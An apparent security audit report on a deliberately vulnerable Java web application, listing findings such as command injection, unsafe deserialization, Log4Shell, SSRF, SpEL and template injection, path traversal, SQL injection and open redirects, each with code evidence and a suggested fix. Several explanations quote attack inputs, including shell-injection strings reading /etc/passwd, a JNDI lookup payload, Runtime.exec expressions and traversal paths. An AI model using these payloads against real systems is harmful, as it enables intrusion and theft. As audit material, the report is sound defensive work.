
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI export/registry with no access control or transport protection
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-284
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The server exports a remote object and binds it in the default RMI registry with no authentication, authorization, access control, security manager, or TLS/SSL. Any reachable client can look up `Hello` and invoke its methods over plaintext RMI; if the `Hello` interface exposes any sensitive or dangerous operations, they are reachable without credentials. RMI also relies on Java serialization, so exposing it to untrusted networks increases risk of deserialization/remote-invocation abuse. Restrict the registry/export to trusted networks, add authentication/authorization and a security manager, and use encrypted/authenticated transport or a safer RPC mechanism.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The user-controlled `filepath` query parameter is concatenated directly into a shell command executed via `sh -c`. An attacker can supply input such as `/tmp;cat /etc/passwd` (as shown in the javadoc) and arbitrary shell commands will run with the privileges of the application process. This yields full remote code execution on the host.

### [CRITICAL] OS command injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` header is concatenated into a `sh -c` command. A request with a crafted Host header (e.g., `hacked;cat /etc/passwd`) executes arbitrary shell commands, giving remote code execution. Additionally, because the command is `curl <host>`, the endpoint can be abused for SSRF/outbound requests to attacker-chosen destinations.

### [HIGH] Filter-based sanitization for command injection (`/codeinject/sec`)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
...
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The endpoint relies on a blacklist-style `cmdFilter` before interpolating the value into a shell string. Blacklist filtering of shell metacharacters is inherently bypassable (encoding, quoting, alternative separators, whitespace/newline tricks, etc.), and the value is still concatenated into a `sh -c` string rather than passed as a safe argument. Even if the filter blocks some payloads, the design remains injectable and should not be trusted; the correct fix is to avoid shell invocation entirely (e.g., pass arguments as a `ProcessBuilder` array without `sh -c`).

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin with credentialed CORS (`/cors/vuln/origin`)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint copies the request's `Origin` header verbatim into `Access-Control-Allow-Origin` and simultaneously enables `Access-Control-Allow-Credentials: true`. Any attacker-controlled website can make a cross-origin request to this endpoint; the browser will then expose the response (containing `info`, and in similar patterns user data) to the attacker's page and will send cookies along with the request. This is the classic credentialed-CORS bypass, allowing an attacker to read authenticated responses from the victim's browser.

### [MEDIUM] Wildcard CORS origin (`/cors/vuln/setHeader`)
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint unconditionally returns `Access-Control-Allow-Origin: *`, allowing any origin to read the response. By itself (without `Access-Control-Allow-Credentials`) it does not expose credentialed data, but it is an intentionally permissive endpoint that leaks the endpoint's response to any origin and is a footgun if credentials are ever added or if the response contains sensitive data.

### [LOW] Origin-reflection endpoint without whitelist in `/sec/checkOrigin` fallback path
- **File**: `src/main/java/org/joychou/controller/Cors.java:113`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```
- **Explanation**: The whitelist check relies entirely on `SecurityUtil.checkURL(origin)`. If that helper is bypassed or misconfigured (e.g., substring/suffix matching on the origin), any origin passing the check is reflected back with credentials enabled. Additionally, when `origin` is null the header is set to null (removed), which is safe, but the logic is fragile: the response is only safe if `checkURL` is correct, and the endpoint returns `LoginUtils.getUserInfo2JsonStr(request)` — user data — to any origin that passes the check. This is a weakness worth flagging for verification of the whitelist implementation.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure deserialization of untrusted cookie data (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The `rememberMe` cookie value is base64-decoded and passed directly to `ObjectInputStream.readObject()` with no class filtering. An attacker can craft a serialized payload (e.g., a Commons-Collections gadget chain), base64-encode it, set it as the cookie, and trigger arbitrary code execution on the server. The endpoint is unauthenticated and the class javadoc even documents the exploit (`ysoserial.jar CommonsCollections5 "open -a Calculator"`).

### [CRITICAL] Jackson polymorphic deserialization with default typing enabled (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` causes Jackson to instantiate arbitrary classes from the JSON payload (including attacker-controlled class names). The `payload` parameter is attacker-controlled, so a crafted JSON body can instantiate gadget classes (e.g., JNDI-related or other gadget chains) and achieve remote code execution. The commented-out payload in the source (`org.jsecurity.realm.jndi.JndiRealmFactory` with an attacker-controlled LDAP URL) demonstrates the intended attack.

### [HIGH] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```
            AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
            in.readObject();
```
- **Explanation**: The "secure" endpoint relies on a blacklist (`AntObjectInputStream`) to reject dangerous classes. Blacklist-based filtering is inherently incomplete — classes not on the list (or alternative gadget chains using allowed classes) can still be deserialized, and the filter only catches `InvalidClassException`. This is a weak control rather than a robust fix; the correct approach is an allowlist (e.g., `ObjectInputFilter` with an allowlist) or avoiding Java serialization entirely.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure deserialization via Fastjson auto-type (RCE)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: `JSON.parseObject(params)` deserializes attacker-controlled request body using Fastjson's default auto-type handling. A crafted JSON payload with an `@type` field (e.g., `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`) causes Fastjson to instantiate and invoke arbitrary gadget chains, leading to remote code execution on the server. The endpoint is unauthenticated and accepts arbitrary POST bodies, so any remote attacker can trigger it. The file itself contains a working exploit payload in `main()` (line 32) demonstrating the attack path. The fix is to disable auto-type (e.g., `JSON.parseObject(params, Feature.DisableAutoType)` or a safe parser/`@JSONType` allowlist) and avoid parsing untrusted JSON with the default configuration.

### [LOW] Exception details returned to client
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```
return e.toString();
```
- **Explanation**: The raw exception string (including class names and internal details) is returned to the caller, leaking internal implementation details that can aid further exploitation.

_No vulnerabilities found._ — not applicable; the above findings apply.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path traversal / arbitrary file write via unsanitized original filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is attacker-controlled and is concatenated directly onto `/tmp/` without normalization or validation. A filename like `../../etc/cron.d/evil` or `../../../root/.ssh/authorized_keys` resolves outside `/tmp/`, letting an unauthenticated attacker write arbitrary bytes to arbitrary locations writable by the application (e.g., overwrite config, cron jobs, web-accessible files). The same pattern exists at line 144 in `uploadPicture` (`Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename())`), and in `convert()` at line 178 where the suffix derived from the filename (`fileName.substring(fileName.lastIndexOf("."))`) is concatenated onto the UUID path, allowing traversal via a suffix containing `/` (e.g., filename `x.png/../../evil`).

### [HIGH] Arbitrary file deletion via traversal in `deleteFile`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107`
- **CWE**: CWE-22
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
```
- **Explanation**: `filePath` is built from the unsanitized original filename. When validation fails (bad suffix, bad MIME, or non-image content), `deleteFile(filePath)` is called on that attacker-controlled path. A filename such as `../../important/file` causes the application to delete an arbitrary file it has permission to remove (e.g., `/etc/...`, application data). The same applies at lines 125, 136, and 148.

### [HIGH] Unauthenticated file upload endpoints
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50`
- **CWE**: CWE-306
- **Evidence**:
```java
@PostMapping("/upload")
public String singleFileUpload(@RequestParam("file") MultipartFile file,
                               RedirectAttributes redirectAttributes) {
```
- **Explanation**: Neither `/file/upload` nor `/file/upload/picture` (nor the GET mappings) are protected by any authentication/authorization check — no `@PreAuthorize`, no security filter annotation, no session check. Any anonymous user can upload files to the server, and `/file/upload` performs no validation at all (no suffix, MIME, or content check), enabling arbitrary file placement.

### [MEDIUM] Unvalidated suffix/filename handling causing exceptions and unsafe temp-file path
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-20
- **Evidence**:
```java
String Suffix = fileName.substring(fileName.lastIndexOf(".")); // 获取文件后缀名
```
- **Explanation**: If the filename contains no `.`, `lastIndexOf` returns -1 and `substring(-1)` throws `StringIndexOutOfBoundsException`, producing a 500 error (minor DoS). Additionally, the suffix is used unsanitized in `convert()` (line 176-178) to build `randomFilePath`, and `convert()` returns `null` when `createNewFile()` fails, which is then passed to `isImage(null)` causing an NPE. The static mutable `randomFilePath` field (line 36) is shared across requests/threads, causing cross-request races where one request can delete another's temp file.

### [LOW] MIME-type blacklist validation is bypassable
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:113`
- **CWE**: CWE-434
- **Evidence**:
```java
String[] mimeTypeBlackList = {
        "text/html",
        "text/javascript",
        ...
};
for (String blackMimeType : mimeTypeBlackList) {
    if (SecurityUtil.replaceSpecialStr(mimeType).toLowerCase().contains(blackMimeType)) {
```
- **Explanation**: The check is a blacklist on the client-supplied `Content-Type` header, which is fully attacker-controlled and can be set to any value (e.g., `image/png`). Combined with the suffix whitelist and `ImageIO.read` content check, the practical impact is limited, but the MIME check provides no real protection and should not be relied upon; the suffix check is also case-insensitive but the file is written with the original (un-normalized) name, so case/encoding tricks and the traversal issues above remain.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] JWT session cookie set without HttpOnly (and SameSite)
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004 (Sensitive Cookie Without HttpOnly Flag)
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The `USER_COOKIE` cookie carries the JWT used to authenticate the user, but it is created without `cookie.setHttpOnly(true)` (and no SameSite attribute). Any JavaScript running in the page (e.g., via an XSS flaw or third-party script) can read the token via `document.cookie` and exfiltrate it, allowing an attacker to replay the token and impersonate the user. `setSecure(true)` only protects against plaintext transmission, not client-side access. The cookie should be marked HttpOnly and SameSite=Lax/Strict.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Unsanitized user input passed to vulnerable Log4j logger (Log4Shell / JNDI injection)
- **File**: `src/main/java/org/joychou.controller/Log4j.java:20`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-917 (Improper Neutralization of Special Elements used in a Command)
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` request parameter is attacker-controlled and is passed directly as the message to a Log4j logger. On a vulnerable Log4j version (e.g., 2.x with JNDI lookup enabled), the message is interpreted as a lookup expression, so a request such as `/log4j?token=${jndi:ldap://attacker/...}` triggers server-side JNDI resolution. This can lead to remote code execution, internal network access, or data exfiltration. The same pattern is repeated in `main` (line 26). Fix by upgrading Log4j to a patched version and/or logging with parameterized messages (`logger.error("{}", token)`) and disabling JNDI lookups.

### [CRITICAL] Same vulnerable pattern in `main`
- **File**: `src/main/java/org/joychou.controller/Log4j.java:26`
- **CWE**: CWE-502
- **Evidence**:
```
String poc = "${jndi:ldap://127.0.0.1:1389/0iun75}";
logger.error(poc);
```
- **Explanation**: The hardcoded JNDI payload is passed to the logger, demonstrating the same injection path. If this code path is reachable in a deployed/test environment with a vulnerable Log4j, it triggers the same JNDI lookup. Remove the payload and upgrade the dependency.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Unauthenticated arbitrary file read via path traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
```
private String getImgBase64(String imgFile) throws IOException {
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
    } else {
        return "File doesn't exist or is not a file.";
    }
}
```
- **Explanation**: The `/path_traversal/vul` endpoint accepts a user-controlled `filepath` and passes it directly to `File`/`Paths.get`/`Files.readAllBytes`, then returns the file contents base64-encoded. An attacker can request paths such as `../../../../../etc/passwd` or absolute paths to read arbitrary readable files, including application secrets and configuration files, with no authentication or path validation.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Arbitrary expression execution / remote code execution in `/vuln1`
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:20`
- **CWE**: CWE-94
- **Evidence**:
```
String express = WebUtils.getRequestBody(req);
...
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The raw request body is executed as a QLExpress expression with no request-scoped restriction and with security-risk methods allowed (`true`). The file comment itself shows the intended attack pattern (`URLClassLoader` + `loadClass(...).newInstance()`), so an attacker can load and instantiate attacker-controlled classes and achieve remote code execution.

### [HIGH] `/sec` endpoint does not reliably enforce the intended restriction
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:31`
- **CWE**: CWE-94
- **Evidence**:
```
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: Although the code attempts to forbid security-risk methods and allow only `String#length`, it still passes `true` for the risk-method allowance and `null` for a request-scoped strategy. The static `QLExpressRunStrategy` configuration is also global/shared rather than isolated per request, so the intended “only length” posture is not reliably enforced and can be bypassed/raced. This leaves the endpoint exposed to the same expression-injection/RCE class of attack as `/vuln1`.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Command injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` with no validation or sanitization. Any unauthenticated caller can hit `/rce/runtime/exec?cmd=<arbitrary command>` and execute arbitrary shell commands on the server with the application's privileges.

### [CRITICAL] Command injection via ProcessBuilder with shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The user-controlled `cmd` is passed as an argument to `/bin/sh -c`, so arbitrary shell commands are executed. Unauthenticated remote command execution is possible via `/rce/ProcessBuilder?cmd=...`.

### [CRITICAL] Remote code execution via GroovyShell evaluation
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` parameter is evaluated as Groovy code by the GroovyShell. An attacker can supply arbitrary Groovy expressions (e.g., `"open -a Calculator".execute()`) to achieve full remote code execution on the server.

### [CRITICAL] Unsafe YAML deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` uses the default (unsafe) constructor, which instantiates arbitrary Java objects from YAML tags. An attacker can submit a crafted YAML payload (e.g., a `javax.script.ScriptEngineManager` / `URLClassLoader` chain) to load and execute remote code. Note the sibling endpoint `/sec/yarm` correctly uses `SafeConstructor`; this one does not.

### [CRITICAL] Remote code execution via remote script loading
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is interpolated into a `load()` call and evaluated by the Nashorn JS engine. An attacker can supply a URL to a remote script containing arbitrary Java/JS code (e.g., `java.lang.Runtime.getRuntime().exec(...)`), achieving remote code execution. It also allows the server to fetch attacker-controlled URLs (SSRF-like behavior).

Note: `/rce/sec/yarm` (line 116-120) uses `SafeConstructor` and is not vulnerable. The `main` method (line 134) is not exposed via HTTP and is not a web-reachable flaw.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL string executed via `Statement`. An attacker can inject arbitrary SQL (e.g., `joychou' OR '1'='1`) to bypass the filter and dump the entire `users` table, including passwords, which are returned in the response body (`res_pwd` is appended to `result`).

### [CRITICAL] SQL injection via PreparedStatement with concatenated SQL
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The SQL is built by concatenating the untrusted `username` parameter before being passed to `prepareStatement`, so no parameter binding occurs. The `PreparedStatement` provides no protection; an attacker can inject arbitrary SQL (e.g., `joychou' or 'a'='a`) and read all usernames/passwords, which are returned in the response.

### [CRITICAL] SQL injection via MyBatis mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:182`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The endpoint passes the raw `username` parameter to a mapper method documented as vulnerable (`select * from users where username = 'joychou' or '1'='1'`). The untrusted input is interpolated into the query, allowing an attacker to inject `' or '1'='1` and retrieve all users.

### [CRITICAL] SQL injection via MyBatis mapper (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:192`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The raw `username` parameter is passed to a mapper method documented as vulnerable (`select * from users where username like '%joychou' or '1'='1%'`). Injection via `' or '1'='1` bypasses the LIKE filter and returns all users.

### [HIGH] SQL injection via MyBatis ORDER BY (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:202`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The raw `sort` parameter is passed to a mapper method documented as vulnerable (`select * from users order by id desc-- asc`). An attacker can inject arbitrary ORDER BY clauses (e.g., `id desc--`) to manipulate query structure and extract data.

### [HIGH] Sensitive credential disclosure in HTTP responses
- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-200
- **Evidence**:
```
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: The `/jdbc/vuln`, `/jdbc/sec`, and `/jdbc/ps/vuln` endpoints return the `password` column of every matching user in the response body (and log it). Any caller can retrieve stored credentials directly.

## src/main/java/org/joychou/controller/SSRF.java

### [HIGH] Unauthenticated SSRF via URLConnection (`/urlConnection/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The endpoint passes the user-supplied `url` directly to `HttpUtils.URLConnection` with no protocol allowlist, no SSRF hook, and no host validation. An attacker can reach internal services, cloud metadata endpoints (e.g., `http://169.254.169.254/latest/meta-data`), or read local files via `file:///etc/passwd` (as the javadoc example shows).

### [HIGH] Unauthenticated SSRF / local file read via `openStream` (`/openStream`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
```
- **Explanation**: No protocol or host validation is applied; `new URL(url).openStream()` supports `file:`, `http:`, `ftp:`, etc. An attacker can read arbitrary local files (e.g., `file:///etc/passwd`) and stream their contents back in the HTTP response body. The response also echoes a filename derived from the URL in the `content-disposition` header, which may enable header injection depending on `WebUtils` behavior.

### [HIGH] Unauthenticated SSRF via HttpURLConnection (`/HttpURLConnection/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No SSRF protection (no `SecurityUtil.startSSRFHook()`, no protocol check). The attacker-controlled URL is fetched server-side, enabling internal network access and file/metadata reads.

### [HIGH] Unauthenticated SSRF via HttpAsyncClients (`/HttpSyncClients/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: No validation or SSRF hook; the attacker-supplied URL is fetched server-side, allowing internal network access and data exfiltration.

### [HIGH] Unauthenticated SSRF via RestTemplate (`/restTemplate/vuln1` and `/restTemplate/vuln2`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}

@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Both endpoints pass the attacker-controlled URL to server-side HTTP clients with no protocol/host validation or SSRF hook. `vuln2` follows redirects by default, so even a validated URL can be redirected to internal targets; `vuln1` still allows direct internal requests.

### [HIGH] Unauthenticated SSRF via Hutool HttpUtil (`/hutool/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The attacker-supplied URL is fetched with no validation or SSRF hook, enabling internal network access and data exfiltration.

### [HIGH] SSRF bypass via DNS-rebind/redirect in `/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The check is performed with `checkSSRFWithoutRedirect` (no redirect following), but the actual request uses `HttpUtil.get(url)`, which follows redirects. An attacker can supply a URL that passes the initial check but redirects to an internal/metadata address, bypassing the validation. Additionally, the endpoint mutates global JVM security state (`networkaddress.cache.negative.ttl=0`), degrading DNS caching for the whole application.

### [MEDIUM] SSRF via `/openStream` filename header derived from URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123`
- **CWE**: CWE-113
- **Evidence**:
```
String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
// download
response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The `content-disposition` header is built from the attacker-controlled URL without sanitization. If the URL contains CR/LF or header-significant characters, it can lead to response-header injection (e.g., splitting the header or injecting additional headers), and the filename is reflected to the client.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection via Velocity.evaluate
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is passed directly to `Velocity.evaluate`, which evaluates attacker-controlled Velocity expressions. An unauthenticated attacker can supply a template that reaches Java reflection/runtime APIs and execute arbitrary commands in the application process (e.g., `$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("...")`), leading to remote code execution and full compromise of the host/service.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL injection leading to remote code execution via unrestricted expression evaluation
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```
ExpressionParser parser = new SpelExpressionParser();
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The `value` request parameter is parsed and evaluated by `SpelExpressionParser` with no restricted context. An attacker can supply a SpEL expression such as `T(java.lang.Runtime).getRuntime().exec("...")` to execute arbitrary commands in the application process.

### [CRITICAL] SpEL injection via StandardEvaluationContext with TemplateParserContext
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: User-controlled input is parsed with `TemplateParserContext` and evaluated in a full `StandardEvaluationContext`, which permits type references and method calls. An attacker can inject expressions like `#{T(java.lang.Runtime).getRuntime().exec('...')}` to achieve arbitrary code execution.

Note: `/spel/sec` uses `SimpleEvaluationContext.forReadOnlyDataBinding()`, which is the intended restricted/read-only approach and is not reported as exploitable.

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open redirect via unvalidated `redirect:` view name
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the redirect view name with no validation or allowlist. An attacker can supply an absolute external URL (e.g. `?url=https://evil.example/phish`) and the app will issue a redirect to it, enabling phishing/credential-harvesting and abuse of the application's trusted origin.

### [MEDIUM] Open redirect via unvalidated `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The attacker-controlled `url` is written verbatim into the `Location` header of a 301 response. Any external URL can be used, so the application becomes a trusted open redirector for phishing and malicious link distribution.

### [MEDIUM] Open redirect via unvalidated `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
